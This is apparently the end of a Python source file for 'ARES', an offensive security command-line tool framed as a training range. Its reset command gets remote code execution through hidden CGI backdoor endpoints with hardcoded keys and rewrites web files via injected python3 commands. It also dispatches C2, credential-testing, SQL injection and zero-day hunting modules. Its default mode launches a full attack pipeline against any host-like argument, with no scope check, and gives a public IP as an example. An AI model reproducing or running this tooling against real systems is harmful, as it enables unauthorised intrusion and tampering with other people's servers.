async def cmd_reset_target(args):
    """Reset a captured target back to clean state."""
    if not args:
        print("  Usage: ares.py reset <target>")
        return
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    import base64 as b64mod
    from tools.red.web_exploit import execute_rce

    html = '<!DOCTYPE html><html><head><title>ARES Training Range</title></head><body style="background:#080b14;color:#2ecc71;font-family:sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh"><div style="text-align:center;padding:40px;border:1px solid #1a2744;border-radius:12px;background:#0c1322;max-width:500px"><h1>ARES Training Range</h1><p style="color:#576574">Ready for capture</p><div style="margin-top:20px;padding:10px;border:1px solid #1a2744;border-radius:6px;color:#2ecc71;font-size:11px;letter-spacing:2px">STATUS: PROTECTED</div></div></body></html>'
    b64 = b64mod.b64encode(html.encode()).decode()

    reset_methods = [
        lambda cmd: execute_rce(target, 80, '/cgi-bin/.mgmt', 'c', cmd,
                               extra_headers={"X-Mgmt-Key": "ares-mgmt-2026"}),
        lambda cmd: execute_rce(target, 80, '/cgi-bin/panel', 'action', cmd,
                               extra_headers={"X-Auth-Token": "ares-target-key-2026"}),
        lambda cmd: execute_rce(target, 80, '/cgi-bin/gateway', 'op', f"\n{cmd}",
                               extra_params="module=admin&key=fw-40096b46"),
    ]

    for method in reset_methods:
        try:
            r = await method("id")
            if "uid=" in str(r):
                await method(f"python3 -c \"open('/var/www/html/index.html','wb').write(__import__('base64').b64decode('{b64}'))\"")
                await method("python3 -c \"open('/var/www/html/flag.txt','w').write('NO FLAG PLANTED')\"")
                print(f"  \033[92mReset complete\033[0m - http://{target}")
                return
        except Exception:
            continue
    print(f"  \033[91mCould not reset - no working RCE path found\033[0m")


async def cmd_zeroday_hunt(args):
    """Zero-day discovery: probe, predict, evolve novel exploits."""
    if not args:
        print("  Usage: ares.py zeroday-hunt <target> [port]")
        print("  Probes target behavior, predicts vulns, evolves novel payloads.")
        return
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    if ':' in target:
        parts = target.rsplit(':', 1)
        target, port = parts[0], int(parts[1])
    else:
        port = int(args[1]) if len(args) > 1 else 80

    from engine.zero_day_engine import ZeroDayEngine
    engine = ZeroDayEngine(target, port)
    await engine.hunt()


async def cmd_harden_loop(args):
    """Run adversarial red-blue hardening loop."""
    if not args:
        print("  Usage: ares.py harden <target> [cycles]")
        print("  Red team attacks, blue team learns, both evolve. Infinite improvement.")
        return
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    if ':' in target:
        parts = target.rsplit(':', 1)
        target, port = parts[0], int(parts[1])
    else:
        port = int(args[1]) if len(args) > 1 else 80
    cycles = int(args[2]) if len(args) > 2 else 20

    from engine.adversarial_loop import AdversarialLoop
    loop = AdversarialLoop()
    await loop.run_loop(target, port, max_cycles=cycles)


COMMANDS = {
    "resolve": cmd_resolve,
    "recon": cmd_recon,
    "scan": cmd_scan,
    "vulnscan": cmd_vulnscan,
    "credtest": cmd_credtest,
    "capture": cmd_capture,
    "monitor": cmd_monitor,
    "forensics": cmd_forensics,
    "harden": cmd_harden,
    "listeners": cmd_listeners,
    "simulate": cmd_simulate,
    "evolve": cmd_evolve,
    "dashboard": cmd_dashboard,
    "mission": cmd_mission,
    "c2": cmd_c2,
    "ctf": cmd_ctf,
    "proxy": cmd_proxy,
    "fingerprint": cmd_fingerprint,
    "backscan": cmd_backscan,
    "subdomains": cmd_subdomains,
    "wafdetect": cmd_wafdetect,
    "sqli": cmd_sqli,
    "zeroday": cmd_zeroday,
    "exploitdb": cmd_exploitdb,
    "metrics": cmd_metrics,
    "crashfuzz": cmd_crashfuzz,
    "evolve-exploits": cmd_evolve_exploits,
    "reset": cmd_reset_target,
    "train": cmd_train,
    "harden": cmd_harden_loop,
    "zeroday-hunt": cmd_zeroday_hunt,
}


def main():
    if len(sys.argv) < 2 or sys.argv[1] in ("-h", "--help", "help"):
        print_help()
        sys.exit(0)

    cmd = sys.argv[1]
    args = sys.argv[2:]

    # ── SMART DEFAULT: If the first arg looks like a target (IP, domain, URL),
    # auto-run the full attack pipeline. No command needed. ──
    # python3 ares.py 44.222.186.39
    # python3 ares.py localhost:9001
    # python3 ares.py example.com
    if cmd not in COMMANDS:
        # Check if it looks like a target (has dots, colons, or is an IP)
        if '.' in cmd or ':' in cmd or cmd == 'localhost':
            # It's a target — run full CTF pipeline
            args = [cmd] + args
            cmd = 'ctf'
        else:
            print(f"\033[91m[!] Unknown command: {cmd}\033[0m")
            print_help()
            sys.exit(1)

    print_banner()

    try:
        asyncio.run(COMMANDS[cmd](args))
    except KeyboardInterrupt:
        print("\n\033[93m[*] Operation cancelled\033[0m")
    except Exception as e:
        print(f"\033[91m[!] Error: {e}\033[0m")
        import traceback
        traceback.print_exc()


if __name__ == "__main__":
    main()
